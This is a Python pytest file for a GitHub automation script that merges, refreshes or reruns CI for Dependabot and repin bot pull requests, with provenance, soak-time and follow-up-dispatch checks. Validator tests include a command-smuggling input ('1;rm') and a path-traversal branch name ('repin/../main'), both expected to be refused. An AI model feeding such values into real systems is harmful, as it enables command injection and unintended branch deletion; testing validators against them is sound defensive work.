def test_a_repin_pull_request_changes_cargo_files_only(names):
    skipped(with_files(repin_merge(), names), "B8")


@pytest.mark.parametrize("status", ["removed", "renamed", "added", "copied", "changed"])
def test_a_file_not_merely_modified_is_skipped(status):
    skipped(with_files(dependabot_merge(), ["Cargo.lock"], status), "B8")


def test_a_files_listing_that_may_be_truncated_or_disagrees_is_skipped():
    case = dependabot_merge()
    case.pr["changed_files"] = 2
    skipped(case, "B8")
    case = with_files(dependabot_merge(), [f"c{i}/Cargo.toml" for i in range(100)])
    skipped(case, "B8")
    case = dependabot_merge()
    del case.pr["changed_files"]
    skipped(case, "unexpected API shape")


def test_a_repin_merge_deletes_the_repin_branch():
    _, writes = bot_act(repin_merge(), "merge", "repin")
    assert writes[-1] == ("delete", OWNER, "gateway", REPIN_BRANCH)


def test_a_behind_bot_refresh_is_one_update_branch_at_the_judged_head_and_deletes_nothing():
    """ADR-1119. The refresh leg calls update-branch with `expected_head_sha` the
    head the re-evaluation judged (GitHub answers 422 if it moved), and never
    merges or deletes: a later run merges once CI is green on the new head."""
    case = dependabot_behind()
    done, writes = bot_act(case, "refresh", "dependabot")
    assert writes == [("update_branch", OWNER, "task", 106, {"expected_head_sha": case.head})]
    assert done.startswith("brought yadgarhq/task#106 up to date")


def test_a_bot_leg_never_merges_a_behind_pull_request_nor_refreshes_an_up_to_date_one():
    """M1: the leg's action must be the re-evaluation's. A merge leg on a behind
    pull request (it fell behind since evaluate) writes nothing, and so does a
    refresh leg on an up-to-date one."""
    for case, action in ((dependabot_behind(), "merge"), (strict(dependabot_behind()), "merge"),
                         (dependabot_merge(), "refresh")):
        writes = []
        with pytest.raises(sweep.Skip, match="M1"):
            sweep.act(Fake(case.data, writes), Fake(case.data, writes), OWNER, case.repo, case.n,
                      case.head, action, classes(), BOT_NOW, "dependabot")
        assert writes == []


@pytest.mark.parametrize("refusal", ["HTTP 422", "HTTP 409", "HTTP 405"])
def test_a_refused_update_branch_is_a_skip(refusal):
    case = dependabot_behind()
    writes = []
    with pytest.raises(sweep.Skip, match="M2"):
        sweep.act(Fake(case.data, writes), Fake(case.data, writes, refuse_update=refusal), OWNER,
                  "task", 106, case.head, "refresh", classes(), BOT_NOW, "dependabot")
    assert [w[0] for w in writes] == ["update_branch"]


@pytest.mark.parametrize("denial", ["HTTP 403", "HTTP 401", "HTTP 404", "no usable auth"])
def test_an_update_branch_call_that_is_not_githubs_verdict_reds(denial):
    case = dependabot_behind()
    with pytest.raises(Refusal, match="M2"):
        sweep.act(Fake(case.data), Fake(case.data, refuse_update=denial), OWNER, "task", 106,
                  case.head, "refresh", classes(), BOT_NOW, "dependabot")


def test_the_real_client_updates_a_branch_with_exactly_the_expected_head(monkeypatch):
    calls = []
    gh = sweep.SweepGh("t")
    monkeypatch.setattr(gh, "_api", lambda *a, payload=None, **k: calls.append((a, payload)) or "{}")
    gh.update_branch("yadgarhq", "task", 106, "a" * 40)
    assert calls == [(("-X", "PUT", "repos/yadgarhq/task/pulls/106/update-branch"),
                      {"expected_head_sha": "a" * 40})]


def test_a_refused_bot_merge_is_a_skip_and_deletes_nothing():
    case = dependabot_merge()
    writes = []
    with pytest.raises(sweep.Skip, match="M2"):
        sweep.act(Fake(case.data, writes), Fake(case.data, writes, refuse_merge="HTTP 405"), OWNER,
                  "task", 106, case.head, "merge", classes(), BOT_NOW, "dependabot")
    assert [w[0] for w in writes] == ["merge"]


def test_the_merge_re_checks_provenance_on_the_head_it_merges():
    """B3 is read again by `act` right before the merge, on the same head."""
    case = dependabot_merge()
    case.commits[0]["commit"]["verification"]["verified"] = False
    writes = []
    with pytest.raises(sweep.Skip, match="M1"):
        sweep.act(Fake(case.data, writes), Fake(case.data, writes), OWNER, "task", 106,
                  case.head, "merge", classes(), BOT_NOW, "dependabot")
    assert writes == []


def test_a_leg_whose_kind_is_not_the_verdicts_writes_nothing():
    case = dependabot_merge()
    for kind in ("", "repin"):
        writes = []
        with pytest.raises(sweep.Skip, match="M1"):
            sweep.act(Fake(case.data, writes), Fake(case.data, writes), OWNER, "task", 106,
                      case.head, "merge", classes(), BOT_NOW, kind)
        assert writes == []


def test_an_adoption_leg_is_not_handed_a_bot_kind():
    case = merge_case()
    writes = []
    with pytest.raises(sweep.Skip, match="M1"):
        sweep.act(Fake(case.data, writes), Fake(case.data, writes), OWNER, "store", 45, case.head,
                  "merge", classes(), BOT_NOW, "dependabot")
    assert writes == []


def test_a_bot_head_that_moved_since_evaluate_is_not_merged():
    case = dependabot_merge()
    writes = []
    with pytest.raises(sweep.Skip, match="M1: the head moved"):
        sweep.act(Fake(case.data, writes), Fake(case.data, writes), OWNER, "task", 106,
                  "a" * 40, "merge", classes(), BOT_NOW, "dependabot")
    assert writes == []


# the real client


def test_the_sweeper_writes_no_comment():
    """`@dependabot rebase` from the App did nothing (chart#84, 2026-11-01):
    dependabot ignored two of them. The comment path is gone."""
    assert not hasattr(sweep.SweepGh, "comment") and not hasattr(sweep, "REBASE")
    assert "/comments" not in SCRIPT.read_text()


@pytest.mark.parametrize("branch", ["main", "actions-adopt", "repin", "repin/", "repin/../main",
                                    "dependabot/", "feature/dependabot/x", "repin/a/b"])
def test_the_real_client_deletes_no_branch_but_a_bots(branch):
    gh = sweep.SweepGh("token")
    calls = []
    gh._api = lambda *a, **k: calls.append(a)
    with pytest.raises(Refusal):
        gh.delete_branch(OWNER, "task", branch)
    assert calls == []


def test_the_real_client_deletes_a_bot_branch_and_tolerates_it_gone():
    gh = sweep.SweepGh("token")
    calls = []

    def api(*a, **k):
        calls.append((a, k))
        raise Refusal("gh api: Reference does not exist (HTTP 422)")

    gh._api = api
    gh.delete_branch(OWNER, "task", DEPENDABOT_BRANCH)
    assert calls == [(("-X", "DELETE", f"repos/yadgarhq/task/git/refs/heads/{DEPENDABOT_BRANCH}"),
                      {"missing_ok": True})]


# the sweep and the plan


def bot_estate(*cases, adoption=()):
    data = estate(*adoption)
    listing = data[f"orgs/{OWNER}/repos?type=public&per_page=100&page=1"]
    for case in cases:
        for k, v in case.data.items():
            data.setdefault(k, v)
        if case.repo not in [m["name"] for m in listing]:
            listing.append({"name": case.repo, "topics": case.meta["topics"]})
        data.setdefault(f"repos/{OWNER}/{case.repo}/pulls?head={OWNER}:actions-adopt&state=open"
                        f"&per_page=10", [])
        data.setdefault(f"repos/{OWNER}/{case.repo}/pulls?state=open&per_page=100", []).append(
            {"number": case.n, "user": {"login": case.pr["user"]["login"]},
             "head": {"ref": case.pr["head"]["ref"]}})
    return data


def test_the_sweep_finds_bot_pull_requests_in_every_repository():
    data = bot_estate(dependabot_merge(), repin_merge())
    rows, todo = sweep.sweep(Fake(data), OWNER, classes(), BOT_NOW)
    assert sorted(r["n"] for r in rows if r.get("kind")) == [106, 160]
    assert todo == [
        {"repo": "gateway", "n": 160, "head": BotCase("gateway-160").head, "action": "merge",
         "kind": "repin"},
        {"repo": "task", "n": 106, "head": BotCase("task-106").head, "action": "merge",
         "kind": "dependabot"}]


def test_an_adoption_write_keeps_its_plan_row_unchanged():
    data = bot_estate(dependabot_merge(), adoption=("store-45",))
    _, todo = sweep.sweep(Fake(data), OWNER, classes(), BOT_NOW)
    assert todo[0] == {"repo": "store", "n": 45, "head": Case("store-45").head, "action": "merge"}
    assert [t["repo"] for t in todo] == ["store", "task"]


def test_a_bot_write_yields_its_repository_to_an_adoption_write():
    case = Case("store-45")
    rows = [{"repo": "store", "n": 45, "head": case.head, "action": "merge"},
            {"repo": "store", "n": 7, "head": "b" * 40, "action": "merge", "kind": "dependabot"}]
    assert sweep.plan(rows, 10) == [{"repo": "store", "n": 45, "head": case.head, "action": "merge"}]
    assert rows[1]["reason"].startswith("M5")


def test_one_bot_write_per_repository_per_run():
    rows = [{"repo": "a", "n": 1, "head": "a" * 40, "action": "merge", "kind": "dependabot"},
            {"repo": "a", "n": 2, "head": "b" * 40, "action": "merge", "kind": "dependabot"}]
    assert [t["n"] for t in sweep.plan(rows, 10)] == [1]
    assert rows[1]["reason"].startswith("M5")


def test_bot_merges_count_against_the_merge_cap_after_adoption_merges():
    rows = [{"repo": "a", "n": 1, "head": "a" * 40, "action": "merge", "kind": "repin"},
            {"repo": "b", "n": 2, "head": "b" * 40, "action": "merge"}]
    assert sweep.plan(rows, 1) == [{"repo": "b", "n": 2, "head": "b" * 40, "action": "merge"}]
    assert rows[0]["reason"].startswith("M4")


def test_the_sweep_reads_bot_pull_requests_in_a_repository_with_no_class_topic():
    data = bot_estate(dependabot_merge())
    listing = data[f"orgs/{OWNER}/repos?type=public&per_page=100&page=1"]
    [m] = [m for m in listing if m["name"] == "task"]
    m["topics"] = []
    _, todo = sweep.sweep(Fake(data), OWNER, classes(), BOT_NOW)
    assert [t["n"] for t in todo] == [106]


def test_an_archived_or_excluded_repository_has_no_bot_listing_read():
    data = bot_estate(dependabot_merge())
    listing = data[f"orgs/{OWNER}/repos?type=public&per_page=100&page=1"]
    [m] = [m for m in listing if m["name"] == "task"]
    m["archived"] = True
    del data[f"repos/{OWNER}/task/pulls?state=open&per_page=100"]
    assert sweep.sweep(Fake(data), OWNER, classes(), BOT_NOW)[1] == []
    m["archived"] = False
    assert sweep.sweep(Fake(data), OWNER, classes(exclude={"task": "r"}), BOT_NOW)[1] == []


def test_a_person_s_pull_request_is_never_judged_as_a_bot_s():
    data = bot_estate(dependabot_merge())
    data[f"repos/{OWNER}/task/pulls?state=open&per_page=100"].append(
        {"number": 200, "user": {"login": "m-agahi"}, "head": {"ref": "dependabot/cargo/x"}})
    rows, _ = sweep.sweep(Fake(data), OWNER, classes(), BOT_NOW)
    assert 200 not in [r["n"] for r in rows]


def test_a_full_bot_listing_page_is_a_skip_row_not_a_silent_miss():
    data = bot_estate(dependabot_merge())
    data[f"repos/{OWNER}/task/pulls?state=open&per_page=100"] = [{"number": i} for i in range(100)]
    rows, todo = sweep.sweep(Fake(data), OWNER, classes(), BOT_NOW)
    assert todo == []
    assert any(r["repo"] == "task" and "truncated" in r["reason"] for r in rows)


def test_only_the_newest_open_repin_pull_request_in_a_repository_is_judged():
    """2026-10-31: a repin run opened a NEW pull request on the SAME head branch
    while an older one stayed open (task-db #122 and #125, project-db #97 and
    #100, iam-db #124 and #126). Only the newest is judged."""
    data = bot_estate(repin_merge())
    data[f"repos/{OWNER}/gateway/pulls?state=open&per_page=100"].insert(
        0, {"number": 150, "user": {"login": "yadgarhq-bot[bot]"}, "head": {"ref": REPIN_BRANCH}})
    rows, todo = sweep.sweep(Fake(data), OWNER, classes(), BOT_NOW)
    [old] = [r for r in rows if r["n"] == 150]
    assert old["action"] == "skip" and old["reason"].startswith("B4") and "#160" in old["reason"]
    assert [t["n"] for t in todo] == [160]


def test_the_act_command_takes_the_legs_kind(tmp_path, monkeypatch):
    case = dependabot_merge()
    armed_act(tmp_path, monkeypatch, case, Fake)
    monkeypatch.setattr(sweep, "now_utc", lambda: BOT_NOW)
    code = sweep.main(["act", "--owner", OWNER, "--repo", "task", "--n", "106",
                       "--head", case.head, "--action", "merge", "--kind", "dependabot"])
    assert code == 0
    assert "merged yadgarhq/task#106" in (tmp_path / "summary").read_text()


# B9: who pushed every ref update of the head branch (repository activity API)


def test_the_activity_api_shows_a_person_s_push_on_the_recorded_pr():
    """gateway#159 as recorded: m-agahi's update-branch is a `push` by m-agahi."""
    case = BotCase("gateway-159")
    assert [(a["activity_type"], a["actor"]["login"]) for a in case.activity][0] == ("push", "m-agahi")
    case.commits[:] = case.commits[:1]  # even with the merge commit gone from the list
    case.commits[0]["sha"] = case.head
    skipped(case, "B9")


@pytest.mark.parametrize("make, change", [
    (dependabot_merge, lambda c: c.activity[0]["actor"].update(id=7, login="x")),
    (dependabot_merge, lambda c: c.activity[-1]["actor"].update(id=BOT)),
    (dependabot_merge, lambda c: c.activity.insert(0, {"activity_type": "push", "actor": {"id": 7},
                                                       "after": c.head,
                                                       "timestamp": "2026-10-31T22:00:00Z"})),
    (dependabot_merge, lambda c: c.activity[0].update(after="a" * 40)),
    (dependabot_merge, lambda c: c.activity[0].update(activity_type="merge_queue_merge")),
    (dependabot_merge, lambda c: c.activity[0].update(activity_type="branch_deletion")),
    (dependabot_merge, lambda c: c.activity.clear()),
    (dependabot_merge, lambda c: c.activity.extend([dict(c.activity[-1])] * 100)),
    (repin_merge, lambda c: c.activity[0]["actor"].update(id=DEPENDABOT)),
])
def test_a_ref_update_not_pushed_by_the_bot_is_skipped(make, change):
    case = make()
    change(case)
    skipped(case, "B9")


def test_the_bots_own_pushes_are_admitted():
    case = dependabot_merge()
    assert {a["actor"]["id"] for a in case.activity} == {DEPENDABOT}
    assert case.judge()["action"] == "merge"


# B10: the bot soak, parity with the adoption path's T5


def test_a_head_pushed_inside_the_bot_soak_is_not_merged():
    case = dependabot_merge()
    pushed = datetime.datetime(2026, 10, 31, 21, 57, 31, tzinfo=datetime.timezone.utc)
    skipped(case, "B10", now=pushed + datetime.timedelta(minutes=29))
    assert case.judge(now=pushed + datetime.timedelta(minutes=30))["action"] == "merge"
    skipped(case, "B10", cfg=classes(bot_soak_hours=24))


def test_the_bot_soak_counts_from_the_push_of_the_head_not_the_commit_date():
    case = dependabot_merge()
    case.activity[0]["timestamp"] = "2026-11-01T11:50:00Z"
    skipped(case, "B10")


def test_a_behind_pull_request_inside_the_soak_is_not_merged():
    """B10 holds on the behind path too."""
    skipped(dependabot_behind(), "B10", cfg=classes(bot_soak_hours=24))


@pytest.mark.parametrize("make", [dependabot_merge, dependabot_behind])
def test_a_timeline_that_may_be_truncated_is_skipped(make):
    """A full page hides older events: the force-push actors (B3) would read
    only part of it."""
    case = make()
    case.timeline.extend({"event": "labeled"} for _ in range(100 - len(case.timeline)))
    skipped(case, "B3: the timeline may be truncated")
    case.timeline.pop()
    assert case.judge()["action"] == ("merge" if make is dependabot_merge else "refresh")


# --------------------------------------------------------------------------
# the follow-up: the next run, asked for when a bot pull request is due soon
# --------------------------------------------------------------------------
#
# Max, 2026-11-01: bot merges should land within minutes, not at the next cron
# (GitHub fired the schedule every 3-4 h on 2026-10-31). No event from another
# repository reaches this one without a new credential or a webhook, so the run
# that sees a bot pull request held back only by time (B10) or by its own plan
# (M4, M5) dispatches the next run for when it is due. Bounded by `hop`.

PUSHED = datetime.datetime(2026, 10, 31, 21, 57, 31, tzinfo=datetime.timezone.utc)


def test_a_bot_pull_request_inside_the_soak_says_when_it_is_due():
    case = dependabot_merge()
    got = skipped(case, "B10", now=PUSHED + datetime.timedelta(minutes=10))
    assert got["due"] == PUSHED + datetime.timedelta(minutes=30)


def test_only_the_soak_makes_a_row_due():
    case = dependabot_merge()
    case.pr["mergeable"] = None
    got = skipped(case, "U3", now=PUSHED + datetime.timedelta(minutes=10))
    assert "due" not in got


def test_the_follow_up_waits_for_the_soonest_due_row_plus_a_minute():
    rows = [{"repo": "a", "n": 1, "action": "skip", "reason": "B10: x", "due": NOW + datetime.timedelta(minutes=20)},
            {"repo": "b", "n": 2, "action": "skip", "reason": "B10: x",
             "due": NOW + datetime.timedelta(minutes=7, seconds=10)},
            {"repo": "c", "n": 3, "action": "skip", "reason": "V1: red"}]
    assert sweep.follow_up(rows, NOW, 0) == 9


def test_a_row_the_plan_held_back_is_due_at_once():
    for reason in ("M5: one write per repository per run, and this one has it",
                   "M4: the cap of 10 merges per run is reached"):
        rows = [{"repo": "a", "n": 1, "action": "skip", "reason": reason, "kind": "dependabot"}]
        assert sweep.follow_up(rows, NOW, 0) == 1


def test_a_due_time_already_past_is_due_at_once():
    rows = [{"repo": "a", "n": 1, "action": "skip", "reason": "B10", "due": NOW - datetime.timedelta(minutes=5)}]
    assert sweep.follow_up(rows, NOW, 0) == 1


def test_no_follow_up_without_a_due_row_beyond_the_cap_or_past_the_last_hop():
    assert sweep.follow_up([{"repo": "a", "n": 1, "action": "merge"}], NOW, 0) is None
    assert sweep.follow_up([], NOW, 0) is None
    far = [{"repo": "a", "n": 1, "action": "skip", "reason": "B10",
            "due": NOW + datetime.timedelta(minutes=sweep.MAX_WAIT_MINUTES)}]
    assert sweep.follow_up(far, NOW, 0) is None
    held = [{"repo": "a", "n": 1, "action": "skip", "reason": "M5: x"}]
    assert sweep.follow_up(held, NOW, sweep.MAX_HOPS - 1) == 1
    assert sweep.follow_up(held, NOW, sweep.MAX_HOPS) is None


def test_an_adoption_row_held_by_the_plan_is_due_too():
    rows = [{"repo": "a", "n": 1, "action": "skip", "reason": "M4: the cap of 1 merges per run is reached"}]
    assert sweep.follow_up(rows, NOW, 0) == 1


@pytest.mark.parametrize("text, hop", [("", 0), ("0", 0), ("3", 3), (str(6), 6)])
def test_the_hop_input_is_an_integer_from_zero_to_the_last_hop(text, hop):
    assert sweep.MAX_HOPS == 6
    assert sweep.hop_input(text) == hop


@pytest.mark.parametrize("text", ["7", "-1", "01", " 1", "1.0", "x", "1;rm", "99"])
def test_a_hop_input_out_of_range_is_refused(text):
    with pytest.raises(Refusal):
        sweep.hop_input(text)


def live_evaluate(tmp_path, monkeypatch, data, now, hop="", **sweep_overrides):
    out = tmp_path / "out"
    monkeypatch.setenv("GITHUB_OUTPUT", str(out))
    monkeypatch.setenv("GITHUB_STEP_SUMMARY", str(tmp_path / "summary"))
    monkeypatch.setenv("EVENT", "schedule")
    monkeypatch.setenv("REF", "refs/heads/main")
    monkeypatch.setenv("HOP", hop)
    armed = classes(live=True, **sweep_overrides)
    monkeypatch.setattr(sweep, "load", lambda text: armed)
    monkeypatch.setattr(sweep, "SweepGh", lambda token: Fake(data))
    monkeypatch.setattr(sweep, "now_utc", lambda: now)
    code = sweep.main(["evaluate", "--owner", OWNER, "--live"])
    return code, outputs(out) if out.exists() else {}


def test_a_live_evaluate_asks_for_the_next_run_when_a_bot_pull_request_is_due(tmp_path, monkeypatch):
    data = bot_estate(dependabot_merge())
    code, out = live_evaluate(tmp_path, monkeypatch, data, PUSHED + datetime.timedelta(minutes=10), "2")
    assert code == 0
    assert out == {"plan": "[]", "follow_up": "21", "next_hop": "3"}


def test_a_live_evaluate_with_nothing_due_asks_for_nothing(tmp_path, monkeypatch):
    data = bot_estate(dependabot_merge())
    code, out = live_evaluate(tmp_path, monkeypatch, data, BOT_NOW)
    assert code == 0
    assert set(out) == {"plan"} and out["plan"] != "[]"


def test_the_last_hop_asks_for_nothing(tmp_path, monkeypatch):
    data = bot_estate(dependabot_merge())
    _, out = live_evaluate(tmp_path, monkeypatch, data, PUSHED + datetime.timedelta(minutes=10),
                           str(sweep.MAX_HOPS))
    assert out == {"plan": "[]"}


def test_a_bad_hop_input_reds_the_evaluate_run(tmp_path, monkeypatch):
    data = bot_estate(dependabot_merge())
    code, out = live_evaluate(tmp_path, monkeypatch, data, BOT_NOW, "9")
    assert code == 1 and "follow_up" not in out


def test_a_dry_evaluate_never_asks_for_a_follow_up(tmp_path, monkeypatch):
    out = tmp_path / "out"
    monkeypatch.setenv("GITHUB_OUTPUT", str(out))
    monkeypatch.setenv("GITHUB_STEP_SUMMARY", str(tmp_path / "summary"))
    monkeypatch.setattr(sweep, "SweepGh", lambda token: Fake(bot_estate(dependabot_merge())))
    monkeypatch.setattr(sweep, "now_utc", lambda: PUSHED + datetime.timedelta(minutes=10))
    assert sweep.main(["evaluate", "--owner", OWNER, "--classes", str(REPO / "classes.json")]) == 0
    assert outputs(out) == {"plan": "[]"}


def test_the_workflow_takes_a_hop_input_and_hands_it_to_evaluate():
    wf = workflow()
    hop = wf[True]["workflow_dispatch"]["inputs"]["hop"]
    assert hop["type"] == "string" and hop["default"] == "0"
    [step] = [s for s in steps("evaluate") if s.get("id") == "evaluate"]
    assert step["env"]["HOP"] == "${{ inputs.hop }}"
    outs = wf["jobs"]["evaluate"]["outputs"]
    assert outs["follow_up"] == "${{ steps.evaluate.outputs.follow_up }}"
    assert outs["reruns"] == "${{ steps.evaluate.outputs.reruns }}"
    assert outs["next_hop"] == "${{ steps.evaluate.outputs.next_hop }}"


def test_the_follow_up_job_only_dispatches_this_workflow_live_after_act():
    job = workflow()["jobs"]["follow-up"]
    assert job["needs"] == ["evaluate", "act"]
    # `next_hop` is set whenever `follow_up` or `reruns` is (yaadgaar 518 item 5 (a)).
    assert job["if"] == ("${{ !cancelled() && needs.evaluate.outputs.live == 'true'"
                         " && needs.evaluate.outputs.next_hop != '' }}")
    assert job["permissions"] == {"actions": "write", "contents": "read"}
    assert "concurrency" not in job
    assert job["timeout-minutes"] >= sweep.MAX_WAIT_MINUTES + 1
    *setup, decide, step = job["steps"]
    assert [s.get("uses", "").split("@")[0] for s in setup] == [
        "actions/checkout", "", "actions/setup-python", ""]
    # (a) After `act`: which planned reruns took. A refused one asks for nothing.
    assert decide["id"] == "decide" and "uses" not in decide
    assert decide["env"] == {"GH_TOKEN": "${{ github.token }}", "OWNER": "${{ github.repository_owner }}",
                             "FOLLOW_UP": "${{ needs.evaluate.outputs.follow_up }}",
                             "RERUNS": "${{ needs.evaluate.outputs.reruns }}",
                             "NEXT_HOP": "${{ needs.evaluate.outputs.next_hop }}"}
    assert decide["run"] == 'python3 -E -s scripts/sweep.py follow-up --owner "$OWNER"'
    assert "uses" not in step
    assert step["if"] == "steps.decide.outputs.minutes != ''"
    assert step["env"] == {"GH_TOKEN": "${{ github.token }}", "REPO": "${{ github.repository }}",
                           "MINUTES": "${{ steps.decide.outputs.minutes }}",
                           "HOP": "${{ needs.evaluate.outputs.next_hop }}"}
    for s in job["steps"]:
        assert "${{" not in s.get("run", "")
    assert 'repos/${REPO}/actions/workflows/sweep.yaml/dispatches' in step["run"]
    assert '-f "inputs[dry_run]=false"' in step["run"] and '-f "inputs[hop]=${HOP}"' in step["run"]
    assert "-f ref=main" in step["run"]
    assert mints("follow-up") == []


def test_a_bot_merge_the_plan_held_back_asks_for_the_next_run_at_once(tmp_path, monkeypatch):
    """End to end: `plan` marks the held row in place (M4 here), and
    `follow_up` reads that mark from the same rows."""
    data = bot_estate(dependabot_merge(), adoption=("store-45",))
    code, out = live_evaluate(tmp_path, monkeypatch, data, BOT_NOW, max_merges=1)
    assert code == 0
    assert [t["repo"] for t in json.loads(out["plan"])] == ["store"]
    assert (out["follow_up"], out["next_hop"]) == ("1", "1")


# --------------------------------------------------------------------------
# V1r (yaadgaar 518 item 4): a `ci / passed` check run GitHub lost
# --------------------------------------------------------------------------
#
# `fixtures/sweep/lost-check.json` is yadgarhq/yadgar run 41290991069, the ci
# run of yadgar#110, recorded read-only on 2026-11-01 after its one manual
# rerun. Its attempt-1 `ci / passed` job succeeded and that job's check run
# was readable by id, yet `commits/<head>/check-runs` did not list it, so the
# pull request sat BLOCKED. `lost` puts that shape on a green baseline: the
# baseline's own `ci / passed` check leaves the listing but stays readable by
# id, its ci run is attempt 1 (a field the 2026-10-28 recording trimmed), and
# the recorded attempt-1 jobs listing is served for that run, its check run
# urls pointed at this repository and the `ci / passed` one at that check.

LOST = json.loads((FIXTURES / "lost-check.json").read_text())


def utc(when):
    return when.strftime("%Y-%m-%dT%H:%M:%SZ")


def lost(case):
    check = case.check("ci / passed")
    case.checks["check_runs"].remove(check)
    case.checks["total_count"] -= 1
    run = case.run
    run["run_attempt"] = LOST["run_attempt_1"]["run_attempt"]
    # The recording trimmed `created_at`; V1r's age bound reads it. An hour old.
    run["created_at"] = utc((BOT_NOW if isinstance(case, BotCase) else NOW) - datetime.timedelta(hours=1))
    jobs = copy.deepcopy(LOST["jobs_attempt_1"])
    for job in jobs["jobs"]:
        job["check_run_url"] = job["check_run_url"].replace("repos/yadgarhq/yadgar/", f"{case.r}/")
        if job["name"] == "ci / passed":
            job["check_run_url"] = f"{sweep.API}{case.r}/check-runs/{check['id']}"
    case.data[f"{case.r}/actions/runs/{run['id']}/attempts/1/jobs?per_page=100"] = jobs
    case.data[f"{case.r}/check-runs/{check['id']}"] = check
    return case


def passed_job(case):
    [jobs] = [v for k, v in case.data.items() if k.endswith("/attempts/1/jobs?per_page=100")]
    [job] = [j for j in jobs["jobs"] if j["name"] == "ci / passed"]
    return job


def lost_check(case):
    return case.data[f"{case.r}/check-runs/{passed_job(case)['check_run_url'].rsplit('/', 1)[1]}"]


def test_the_recorded_glitch_is_what_it_says():
    assert LOST["run_attempt_1"]["run_attempt"] == 1 and LOST["run_now"]["run_attempt"] == 2
    assert LOST["run_attempt_1"]["status"] == "completed"
    [job] = [j for j in LOST["jobs_attempt_1"]["jobs"] if j["name"] == "ci / passed"]
    assert (job["status"], job["conclusion"], job["run_attempt"]) == ("completed", "success", 1)
    assert job["check_run_url"].endswith(f"/check-runs/{LOST['check_run']['id']}")
    assert LOST["check_run"]["check_suite"]["id"] == LOST["run_attempt_1"]["check_suite_id"]
    assert LOST["jobs_attempt_1"]["total_count"] == len(LOST["jobs_attempt_1"]["jobs"])


def test_a_lost_check_on_an_adoption_pull_request_is_rerun_once():
    case = lost(merge_case())
    got = case.judge()
    assert got["action"] == "rerun", got
    assert got["run"] == case.run["id"] and got["head"] == case.head
    assert got["reason"].startswith("V1r:") and str(case.run["id"]) in got["reason"]
    assert got["due"] == NOW + datetime.timedelta(minutes=sweep.RERUN_WAIT_MINUTES)
    assert not got.get("kind")


def one_run(case):
    """task-106 as recorded has TWO green ci runs on its head (two suites, the
    run ids trimmed). V1r reruns only when exactly one run exists, so this
    keeps the newer one and its `ci / passed` check, and gives the run and
    that check the ids the recording trimmed (any integers: nothing else
    reads them)."""
    older = min(r["check_suite_id"] for r in case.runs["workflow_runs"])
    case.runs["workflow_runs"] = [r for r in case.runs["workflow_runs"] if r["check_suite_id"] != older]
    case.runs["total_count"] = len(case.runs["workflow_runs"])
    case.checks["check_runs"] = [c for c in case.checks["check_runs"] if c["check_suite"]["id"] != older]
    case.checks["total_count"] = len(case.checks["check_runs"])
    case.run["id"] = 41000000000
    case.check("ci / passed")["id"] = 124000000000
    assert case.judge()["action"] in ("merge", "refresh")  # refresh: a behind one (ADR-1119)
    return case


def test_a_bot_pull_request_with_two_ci_runs_on_its_head_is_never_rerun():
    case = dependabot_merge()
    case.checks["check_runs"] = [c for c in case.checks["check_runs"] if c["name"] != "ci / passed"]
    case.checks["total_count"] = len(case.checks["check_runs"])
    skipped(case, "V1: no `ci / passed` check run; not rerun: 2 ci runs for this head, not one")


def test_a_lost_check_on_a_bot_pull_request_is_rerun_once():
    case = lost(one_run(dependabot_merge()))
    got = case.judge()
    assert got["action"] == "rerun", got
    assert got["kind"] == "dependabot" and got["run"] == case.run["id"]


@pytest.mark.parametrize("change", [
    pytest.param(lambda c: passed_job(c).update(conclusion="failure"), id="job-failed"),
    pytest.param(lambda c: passed_job(c).update(conclusion="skipped"), id="job-skipped"),
    pytest.param(lambda c: passed_job(c).update(status="in_progress", conclusion=None), id="job-running"),
    pytest.param(lambda c: passed_job(c).update(name="ci / other"), id="job-missing"),
    pytest.param(lambda c: [j for k, j in c.data.items() if k.endswith("/attempts/1/jobs?per_page=100")][0]
                 ["jobs"].append(dict(passed_job(c))), id="two-passed-jobs"),
    pytest.param(lambda c: [j for k, j in c.data.items() if k.endswith("/attempts/1/jobs?per_page=100")][0]
                 .update(total_count=99), id="jobs-truncated"),
    pytest.param(lambda c: c.run.update(status="in_progress", conclusion=None), id="run-running"),
    pytest.param(lambda c: c.run.update(conclusion="failure"), id="run-failed"),
    pytest.param(lambda c: c.run.update(run_attempt=LOST["run_now"]["run_attempt"]), id="already-rerun"),
    pytest.param(lambda c: c.run.pop("run_attempt"), id="attempt-unknown"),
    pytest.param(lambda c: c.run.update(run_attempt="1"), id="attempt-not-int"),
    pytest.param(lambda c: c.run.update(event="push"), id="run-not-pull-request"),
    pytest.param(lambda c: c.run.update(head_branch="main"), id="run-other-branch"),
    pytest.param(lambda c: c.runs["workflow_runs"].append(dict(c.run, id=1, check_suite_id=2)),
                 id="two-ci-runs"),
    pytest.param(lambda c: c.runs.update(total_count=c.runs["total_count"] + 1), id="runs-truncated"),
    pytest.param(lambda c: passed_job(c).update(
        check_run_url=passed_job(c)["check_run_url"].replace(c.r, "repos/yadgarhq/other")), id="check-elsewhere"),
    pytest.param(lambda c: lost_check(c).update(head_sha="a" * 40), id="check-other-head"),
    pytest.param(lambda c: lost_check(c)["check_suite"].update(id=1), id="check-other-suite"),
    pytest.param(lambda c: lost_check(c)["app"].update(id=99), id="check-other-app"),
    pytest.param(lambda c: lost_check(c).update(conclusion="failure"), id="check-failed"),
])
def test_v1_still_skips_when_the_check_was_not_lost(change):
    """ADR-0645, non-weakening: each of these was a V1 skip before V1r, and
    still is. Nothing is rerun, and the row is no rerun."""
    case = lost(merge_case())
    change(case)
    got = skipped(case, "V1: no `ci / passed` check run")
    assert "run" not in got and "due" not in got


def test_a_check_run_that_is_there_but_red_or_running_is_never_rerun():
    for update in ({"conclusion": "failure"}, {"status": "in_progress", "conclusion": None}):
        case = lost(merge_case())
        check = lost_check(case)
        case.checks["check_runs"].append(dict(check, **update))
        case.checks["total_count"] += 1
        got = skipped(case, "V1: a `ci / passed` check run is not a completed success")
        assert "run" not in got


def rerun_act(case, kind="", writes=None, rerun_fails=None):
    writes = [] if writes is None else writes
    writer = Fake(case.data, writes, refuse_rerun=rerun_fails)
    now = BOT_NOW if isinstance(case, BotCase) else NOW
    done = sweep.act(Fake(case.data, writes), writer, OWNER, case.repo, case.n, case.head, "rerun",
                     classes(), now, kind)
    return done, writes


def test_the_rerun_leg_reruns_the_run_once_and_writes_nothing_else():
    case = lost(merge_case())
    done, writes = rerun_act(case)
    assert writes == [("rerun", OWNER, "store", case.run["id"])]
    assert done.startswith(f"reran {OWNER}/store run {case.run['id']}")


def test_a_bot_rerun_leg_reruns_and_never_merges_or_deletes():
    case = lost(one_run(dependabot_merge()))
    done, writes = rerun_act(case, "dependabot")
    assert writes == [("rerun", OWNER, "task", case.run["id"])]


